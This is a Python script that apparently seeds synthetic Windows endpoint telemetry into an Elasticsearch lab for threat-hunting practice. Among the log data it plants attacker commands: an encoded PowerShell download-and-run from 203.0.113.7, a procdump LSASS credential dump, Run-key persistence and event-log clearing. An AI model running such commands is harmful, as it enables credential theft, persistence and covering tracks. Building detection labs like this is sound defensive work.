#!/usr/bin/env python3
"""Seed synthetic endpoint telemetry (ECS) into the lab cluster. Lab only, stdlib only.

Baseline process activity on a handful of hosts plus two planted behaviours:
  * T1059.001 - WINWORD.EXE spawning powershell.exe with an encoded command (host ws-07)
  * T1003.001 - procdump64.exe opening lsass.exe with full access (host srv-02), next to the
    benign, low-privilege LSASS access every Windows box shows
  * T1547.001 - reg.exe adding a Run key (host ws-11)
  * T1070.001 - wevtutil.exe clearing the Security and System logs (host srv-02)
  * T1047 - whoami.exe whose parent is WmiPrvSE.exe (host ws-02); no hunt playbook covers it
The benign noise contains no scheduled-task activity (schtasks.exe); golden hunts rely on that.

On top of the process noise the hosts also emit ordinary Sysmon 3 (network connection), 11 (file
create), 13 (registry value set), 22 (DNS query) and Windows Security logons (4624, plus a few
isolated 4625 typos) in a separate dataset. Constraints for the negative golden hunts: no
schtasks/at/Task Scheduler artefacts, no 4769, no SMB or admin-share activity (no 5140/5145, no
445/135 connections, no network logons), no log clearing and no Run/RunOnce writes other than the
planted ones. The extra events use their own RNG, so the events above are unchanged.

Usage: seed_host_events.py [--es http://127.0.0.1:9200] [--password ...] [--seed N]
"""

from __future__ import annotations

import argparse
import base64
import datetime as dt
import hashlib
import json
import random
import socket
import struct
import urllib.request

PROCESS_INDEX = "logs-endpoint.events.process-ogarlab"
SYSMON_INDEX = "logs-windows.sysmon_operational-ogarlab"
NETWORK_INDEX = "logs-endpoint.events.network-ogarlab"
SECURITY_INDEX = "logs-windows.security-ogarlab"
TEMPLATE = {
    "index_patterns": ["logs-*-ogarlab"],
    "priority": 500,
    "template": {
        "settings": {"number_of_shards": 1, "number_of_replicas": 0},
        "mappings": {
            "dynamic_templates": [
                {
                    "strings": {
                        "match_mapping_type": "string",
                        "mapping": {"type": "keyword", "ignore_above": 8191},
                    }
                }
            ],
            # same types as ECS/Filebeat, or ES|QL refuses fields that differ between indices
            "properties": {
                "@timestamp": {"type": "date"},
                "source": {"properties": {"ip": {"type": "ip"}, "port": {"type": "long"}}},
                "destination": {"properties": {"ip": {"type": "ip"}, "port": {"type": "long"}}},
                "host": {"properties": {"ip": {"type": "ip"}}},
                "process": {
                    "properties": {"pid": {"type": "long"}, "command_line": {"type": "wildcard"}}
                },
            },
        },
    },
}
HOSTS = ["ws-01", "ws-02", "ws-07", "ws-11", "srv-02"]
USERS = {
    "ws-01": "a.nowak",
    "ws-02": "k.wisniewska",
    "ws-07": "p.zielinski",
    "ws-11": "m.kaczmarek",
    "srv-02": "svc_backup",
}
HOST_IP = {
    "ws-01": "10.10.1.21",
    "ws-02": "10.10.1.22",
    "ws-07": "10.10.1.23",
    "ws-11": "10.10.1.24",
    "srv-02": "10.10.1.50",
}
RESOLVER = "10.10.1.1"
BENIGN = [
    (
        "explorer.exe",
        "chrome.exe",
        '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer',
    ),
    ("services.exe", "svchost.exe", "C:\\Windows\\System32\\svchost.exe -k netsvcs -p"),
    (
        "explorer.exe",
        "WINWORD.EXE",
        '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n',
    ),
    (
        "explorer.exe",
        "OUTLOOK.EXE",
        '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"',
    ),
    ("cmd.exe", "powershell.exe", "powershell.exe -File C:\\Scripts\\inventory.ps1"),
    ("svchost.exe", "taskhostw.exe", "taskhostw.exe Install $(Arg0)"),
    ("explorer.exe", "notepad.exe", "notepad.exe C:\\Users\\Public\\notes.txt"),
    ("WINWORD.EXE", "splwow64.exe", "C:\\Windows\\splwow64.exe 8192"),
]


def iso(ts: dt.datetime) -> str:
    return ts.isoformat().replace("+00:00", "Z")


def process_event(
    ts: dt.datetime, host: str, parent: str, name: str, cmd: str, rng: random.Random
) -> dict:
    return {
        "@timestamp": iso(ts),
        "event": {
            "dataset": "endpoint.events.process",
            "module": "endpoint",
            "category": ["process"],
            "type": ["start"],
            "action": "start",
        },
        "host": {"name": host, "os": {"type": "windows"}},
        "user": {"name": USERS[host]},
        "process": {
            "name": name,
            "command_line": cmd,
            "pid": rng.randrange(1000, 30000),
            "entity_id": f"{host}-{rng.getrandbits(48):012x}",
            "parent": {"name": parent, "entity_id": f"{host}-{rng.getrandbits(48):012x}"},
        },
    }


def lsass_access(ts: dt.datetime, host: str, source: str, path: str, access: str) -> dict:
    return {
        "@timestamp": iso(ts),
        "event": {
            "dataset": "windows.sysmon_operational",
            "module": "windows",
            "code": "10",
            "action": "Process accessed",
            "category": ["process"],
            "type": ["access"],
        },
        "host": {"name": host, "os": {"type": "windows"}},
        "user": {"name": USERS[host]},
        "process": {"name": source, "executable": path},
        "winlog": {
            "event_data": {
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "SourceImage": path,
                "GrantedAccess": access,
            }
        },
    }


def community_id(src: str, dst: str, sport: int, dport: int, proto: int = 6) -> str:
    """Community ID v1 - the same hash Zeek, Suricata and Arkime put on the flow."""
    a, b = socket.inet_aton(src), socket.inet_aton(dst)
    pa, pb = struct.pack("!H", sport), struct.pack("!H", dport)
    if (a, pa) > (b, pb):
        a, b, pa, pb = b, a, pb, pa
    digest = hashlib.sha1(
        struct.pack("!H", 0) + a + b + struct.pack("!BB", proto, 0) + pa + pb
    ).digest()
    return "1:" + base64.b64encode(digest).decode()


def network_event(ts: dt.datetime, sport: int, entity: str) -> dict:
    """Endpoint view of one beacon connection from lab/gen_sample_pcap.py (ports 40000+)."""
    return {
        "@timestamp": iso(ts),
        "event": {
            "dataset": "endpoint.events.network",
            "module": "endpoint",
            "category": ["network"],
            "type": ["start"],
            "action": "connection_attempted",
        },
        "host": {"name": "ws-07", "os": {"type": "windows"}, "ip": ["10.10.1.23"]},
        "user": {"name": USERS["ws-07"]},
        "process": {
            "name": "OneDriveUpdater.exe",
            "pid": 4242,
            "entity_id": entity,
            "executable": "C:\\Users\\p.zielinski\\AppData\\Roaming\\OneDriveUpdater.exe",
        },
        "source": {"ip": "10.10.1.23", "port": sport},
        "destination": {"ip": "203.0.113.7", "port": 80},
        "network": {
            "transport": "tcp",
            "community_id": community_id("10.10.1.23", "203.0.113.7", sport, 80),
        },
    }


# --- additional benign background telemetry (own RNG, appended after the original events) ---

# (process, executable path template with {u}, destination ports); destinations are 198.51.100.x
NET_PROCS = [
    ("chrome.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", [443, 443, 80]),
    ("OUTLOOK.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", [443]),
    ("Teams.exe", "C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe", [443]),
    ("MsMpEng.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe", [443]),
    ("svchost.exe", "C:\\Windows\\System32\\svchost.exe", [443, 80]),
]
DNS_PROCS = [
    ("chrome.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"),
    ("OUTLOOK.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"),
    ("svchost.exe", "C:\\Windows\\System32\\svchost.exe"),
    ("Teams.exe", "C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"),
]
DNS_NAMES = [f"www{i}.example.test" for i in range(12)] + [
    "login.example.test",
    "outlook.example.test",
    "ocsp.example.test",
    "updates.example.test",
    "teams.example.test",
    "ntp.example.test",
]
FILE_EVENTS = [  # (process, executable, path template) - documents, caches, temp; no executables
    (
        "chrome.exe",
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        "C:\\Users\\{u}\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Cache\\f_{n:06x}",
    ),
    (
        "chrome.exe",
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        "C:\\Users\\{u}\\Downloads\\report_{n:04x}.pdf",
    ),
    (
        "WINWORD.EXE",
        "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        "C:\\Users\\{u}\\AppData\\Local\\Temp\\~WRD{n:04x}.tmp",
    ),
    (
        "WINWORD.EXE",
        "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        "C:\\Users\\{u}\\Documents\\notatki_{n:03x}.docx",
    ),
    (
        "OUTLOOK.EXE",
        "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
        "C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Outlook\\Cache_{n:04x}.tmp",
    ),
    (
        "svchost.exe",
        "C:\\Windows\\System32\\svchost.exe",
        "C:\\Windows\\Logs\\CBS\\CbsPersist_{n:06x}.log",
    ),
    (
        "MsMpEng.exe",
        "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe",
        "C:\\ProgramData\\Microsoft\\Windows Defender\\Scans\\History\\Results\\{n:06x}.dat",
    ),
]
# benign registry values (never a Run/RunOnce key): (process, executable, key template, value, data)
REG_EVENTS = [
    ("explorer.exe", "C:\\Windows\\explorer.exe",
     "HKU\\{sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced",
     "Start_TrackProgs", "DWORD (0x00000001)"),
    ("explorer.exe", "C:\\Windows\\explorer.exe",
     "HKU\\{sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs",
     "MRUListEx", "Binary Data"),
    ("WINWORD.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
     "HKU\\{sid}\\Software\\Microsoft\\Office\\16.0\\Word\\Options",
     "LastAccessed", "DWORD (0x00000001)"),
    ("OUTLOOK.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
     "HKU\\{sid}\\Software\\Microsoft\\Office\\16.0\\Outlook\\Preferences",
     "PreviewPaneLayout", "DWORD (0x00000002)"),
    ("MsMpEng.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe",
     "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates",
     "SignaturesLastUpdated", "Binary Data"),
    ("chrome.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "HKU\\{sid}\\Software\\Google\\Chrome\\StabilityMetrics",
     "user_experience_metrics.stability.exited_cleanly", "DWORD (0x00000001)"),
]  # fmt: skip
DOMAIN = "OGARLAB"


def sysmon_base(
    ts: dt.datetime, host: str, code: str, action: str, category: str, etype: str
) -> dict:
    return {
        "@timestamp": iso(ts),
        "event": {
            "dataset": "windows.sysmon_operational",
            "module": "windows",
            "code": code,
            "action": action,
            "category": [category],
            "type": [etype],
        },
        "host": {"name": host, "os": {"type": "windows"}, "ip": [HOST_IP[host]]},
        "user": {"name": USERS[host]},
    }


def proc_block(host: str, name: str, exe: str, rng: random.Random) -> dict:
    return {
        "name": name,
        "executable": exe.format(u=USERS[host]),
        "pid": rng.randrange(1000, 30000),
        "entity_id": f"{host}-{rng.getrandbits(48):012x}",
    }


def security_event(
    ts: dt.datetime, host: str, code: str, ltype: str, user: str, ok: bool, rng: random.Random
) -> dict:
    return {
        "@timestamp": iso(ts),
        "event": {
            "dataset": "windows.security",
            "module": "windows",
            "code": code,
            "action": "logged-in" if ok else "logon-failed",
            "category": ["authentication"],
            "type": ["start"] if ok else ["start", "denied"],
            "outcome": "success" if ok else "failure",
        },
        "host": {"name": host, "os": {"type": "windows"}, "ip": [HOST_IP[host]]},
        "user": {"name": user, "domain": DOMAIN},
        "source": {"ip": "127.0.0.1"},  # local logons only: nothing crosses the network
        "winlog": {
            "channel": "Security",
            "computer_name": f"{host}.ogar.lab",
            "event_id": code,
            "logon": {"type": ltype, "id": f"0x{rng.getrandbits(24):x}"},
            "event_data": {"LogonProcessName": "User32" if ltype != "Service" else "Advapi"},
        },
    }


def extra_events(
    seed: int, noise_start: dt.datetime, span: float, runkey_ts: dt.datetime
) -> list[tuple[str, dict]]:
    """Sysmon 3/11/13/22 and Security 4624/4625 background; independent RNG (stable originals)."""
    rng = random.Random(f"{seed}-extra")
    docs: list[tuple[str, dict]] = []

    def when() -> dt.datetime:
        return noise_start + dt.timedelta(seconds=rng.uniform(0, span))

    sids = {h: f"S-1-5-21-1004336348-1177238915-682003330-{1100 + i}" for i, h in enumerate(HOSTS)}
    for _ in range(350):  # Sysmon 3
        host = rng.choice(HOSTS)
        name, exe, ports = rng.choice(NET_PROCS)
        ev = sysmon_base(when(), host, "3", "Network connection detected", "network", "connection")
        ev["process"] = proc_block(host, name, exe, rng)
        dport = rng.choice(ports)
        ev["source"] = {"ip": HOST_IP[host], "port": rng.randrange(49152, 65535)}
        ev["destination"] = {"ip": f"198.51.100.{rng.randrange(10, 60)}", "port": dport}
        ev["network"] = {"transport": "tcp", "direction": "egress"}
        docs.append((SYSMON_INDEX, ev))
    for _ in range(300):  # Sysmon 11
        host = rng.choice(HOSTS)
        name, exe, tmpl = rng.choice(FILE_EVENTS)
        path = tmpl.format(u=USERS[host], n=rng.getrandbits(24))
        ev = sysmon_base(when(), host, "11", "File created", "file", "creation")
        ev["process"] = proc_block(host, name, exe, rng)
        ev["file"] = {"path": path, "name": path.rsplit("\\", 1)[-1]}
        docs.append((SYSMON_INDEX, ev))
    for _ in range(120):  # Sysmon 13, benign keys
        host = rng.choice(HOSTS)
        name, exe, key, value, data = rng.choice(REG_EVENTS)
        key = key.format(sid=sids[host])
        ev = sysmon_base(when(), host, "13", "Registry value set", "registry", "change")
        ev["process"] = proc_block(host, name, exe, rng)
        ev["registry"] = {
            "path": f"{key}\\{value}",
            "key": key,
            "value": value,
            "data": {"strings": [data], "type": "REG_DWORD" if "DWORD" in data else "REG_BINARY"},
        }
        docs.append((SYSMON_INDEX, ev))
    for _ in range(300):  # Sysmon 22
        host = rng.choice(HOSTS)
        name, exe = rng.choice(DNS_PROCS)
        qname = rng.choice(DNS_NAMES)
        ev = sysmon_base(when(), host, "22", "Dns query", "network", "protocol")
        ev["process"] = proc_block(host, name, exe, rng)
        ev["dns"] = {
            "question": {"name": qname, "type": "A"},
            "resolved_ip": [f"198.51.100.{rng.randrange(10, 60)}"],
        }
        ev["destination"] = {"ip": RESOLVER, "port": 53}
        docs.append((SYSMON_INDEX, ev))
    # the Sysmon view of the planted reg.exe Run-key command on ws-11 (same key, value and data)
    key = f"HKU\\{sids['ws-11']}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    ev = sysmon_base(
        runkey_ts + dt.timedelta(seconds=2),
        "ws-11",
        "13",
        "Registry value set",
        "registry",
        "change",
    )
    ev["process"] = proc_block("ws-11", "reg.exe", "C:\\Windows\\System32\\reg.exe", rng)
    ev["registry"] = {
        "path": f"{key}\\OneDriveSync",
        "key": key,
        "value": "OneDriveSync",
        "data": {
            "strings": ["C:\\Users\\m.kaczmarek\\AppData\\Roaming\\sync.exe"],
            "type": "REG_SZ",
        },
    }
    docs.append((SYSMON_INDEX, ev))
    for host in HOSTS:  # Security: successful local logons
        user = USERS[host]
        for _ in range(8):
            ltype = rng.choice(["Interactive", "Unlock", "Unlock"])
            docs.append(
                (SECURITY_INDEX, security_event(when(), host, "4624", ltype, user, True, rng))
            )
    for _ in range(20):  # service-account logons for the backup agent
        docs.append(
            (
                SECURITY_INDEX,
                security_event(when(), "srv-02", "4624", "Service", "svc_backup", True, rng),
            )
        )
    for host in HOSTS:  # isolated mistyped passwords: one or two per host, in separate halves
        halves = [(0.0, 0.5), (0.5, 1.0)][: rng.choice([1, 2])]
        for lo, hi in halves:
            ts = noise_start + dt.timedelta(seconds=rng.uniform(lo, hi) * span)
            docs.append(
                (
                    SECURITY_INDEX,
                    security_event(ts, host, "4625", "Interactive", USERS[host], False, rng),
                )
            )
    return docs


def build(seed: int, span_hours: float = 2.0) -> list[tuple[str, dict]]:
    """Benign noise is spread over ``span_hours`` ending now; planted events sit in the last two
    hours. A longer span gives every host continuous telemetry over a multi-day window."""
    rng = random.Random(seed)
    now = dt.datetime.now(dt.UTC)
    span = span_hours * 3600 - 600
    noise_start = now - dt.timedelta(hours=span_hours)
    start = now - dt.timedelta(hours=2)
    docs: list[tuple[str, dict]] = []
    for _ in range(400):
        host = rng.choice(HOSTS)
        parent, name, cmd = rng.choice(BENIGN)
        docs.append(
            (
                PROCESS_INDEX,
                process_event(
                    noise_start + dt.timedelta(seconds=rng.uniform(0, span)),
                    host,
                    parent,
                    name,
                    cmd,
                    rng,
                ),
            )
        )
    for host in HOSTS:  # the LSASS access every host has: Defender / system, query-limited
        for _ in range(12):
            docs.append(
                (
                    SYSMON_INDEX,
                    lsass_access(
                        noise_start + dt.timedelta(seconds=rng.uniform(0, span)),
                        host,
                        "MsMpEng.exe",
                        "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe",
                        "0x1000",
                    ),
                )
            )
    # planted: Office -> encoded PowerShell
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    t1 = start + dt.timedelta(minutes=47)
    docs.append(
        (
            PROCESS_INDEX,
            process_event(
                t1,
                "ws-07",
                "WINWORD.EXE",
                "powershell.exe",
                f"powershell.exe -NoP -W Hidden -Enc {enc}",
                rng,
            ),
        )
    )
    docs.append(
        (
            PROCESS_INDEX,
            process_event(
                t1 + dt.timedelta(seconds=4),
                "ws-07",
                "powershell.exe",
                "whoami.exe",
                "whoami /all",
                rng,
            ),
        )
    )
    # planted: credential dumping from LSASS
    t2 = start + dt.timedelta(minutes=71)
    docs.append(
        (
            PROCESS_INDEX,
            process_event(
                t2,
                "srv-02",
                "cmd.exe",
                "procdump64.exe",
                "procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\l.dmp",
                rng,
            ),
        )
    )
    docs.append(
        (
            SYSMON_INDEX,
            lsass_access(
                t2 + dt.timedelta(seconds=1),
                "srv-02",
                "procdump64.exe",
                "C:\\Users\\Public\\procdump64.exe",
                "0x1fffff",
            ),
        )
    )
    # endpoint network events for the beacon in the sample PCAP: same flows, same community ids
    entity = f"ws-07-{rng.getrandbits(48):012x}"
    docs.append(
        (
            PROCESS_INDEX,
            process_event(
                start + dt.timedelta(minutes=48),
                "ws-07",
                "powershell.exe",
                "OneDriveUpdater.exe",
                "C:\\Users\\p.zielinski\\AppData\\Roaming\\OneDriveUpdater.exe -silent",
                rng,
            ),
        )
    )
    for i in range(60):
        docs.append(
            (NETWORK_INDEX, network_event(start + dt.timedelta(seconds=60 * i), 40000 + i, entity))
        )
    # planted last so the RNG draws of every event above stay unchanged
    # planted: Run-key persistence
    t3 = start + dt.timedelta(minutes=83)
    docs.append(
        (
            PROCESS_INDEX,
            process_event(
                t3,
                "ws-11",
                "cmd.exe",
                "reg.exe",
                "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
                "/v OneDriveSync /t REG_SZ "
                "/d C:\\Users\\m.kaczmarek\\AppData\\Roaming\\sync.exe /f",
                rng,
            ),
        )
    )
    # planted: event log clearing
    t4 = start + dt.timedelta(minutes=95)
    for offset, log in ((0, "Security"), (6, "System")):
        docs.append(
            (
                PROCESS_INDEX,
                process_event(
                    t4 + dt.timedelta(seconds=offset),
                    "srv-02",
                    "cmd.exe",
                    "wevtutil.exe",
                    f"wevtutil cl {log}",
                    rng,
                ),
            )
        )
    # planted: remote execution via WMI (T1047). After the events above so their RNG draws stay.
    t5 = start + dt.timedelta(minutes=104)
    docs.append(
        (
            PROCESS_INDEX,
            process_event(t5, "ws-02", "WmiPrvSE.exe", "whoami.exe", "whoami.exe", rng),
        )
    )
    docs.extend(extra_events(seed, noise_start, span, t3))
    return docs


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--es", default="http://127.0.0.1:9200")
    parser.add_argument("--password", default="ogar-lab-elastic")
    parser.add_argument("--seed", type=int, default=11)
    parser.add_argument("--span-hours", type=float, default=2.0, help="spread of benign noise")
    args = parser.parse_args()
    auth = base64.b64encode(f"elastic:{args.password}".encode()).decode()

    def call(method: str, path: str, body: bytes, ctype: str = "application/json") -> dict:
        req = urllib.request.Request(
            args.es + path,
            data=body,
            method=method,
            headers={"Authorization": f"Basic {auth}", "Content-Type": ctype},
        )
        with urllib.request.urlopen(req, timeout=60) as resp:
            return json.loads(resp.read() or b"{}")

    call("PUT", "/_index_template/ogar-lab-host", json.dumps(TEMPLATE).encode())
    for index in (PROCESS_INDEX, SYSMON_INDEX, NETWORK_INDEX, SECURITY_INDEX):
        try:
            call("DELETE", f"/{index}", b"")
        except urllib.error.HTTPError:
            pass
    docs = build(args.seed, args.span_hours)
    lines = []
    for index, doc in docs:
        lines.append(json.dumps({"index": {"_index": index}}))
        lines.append(json.dumps(doc))
    result = call(
        "POST", "/_bulk?refresh=true", ("\n".join(lines) + "\n").encode(), "application/x-ndjson"
    )
    if result.get("errors"):
        raise SystemExit(f"bulk errors: {json.dumps(result)[:500]}")
    print(f"indexed {len(docs)} host events into logs-*-ogarlab")


if __name__ == "__main__":
    import urllib.error

    main()
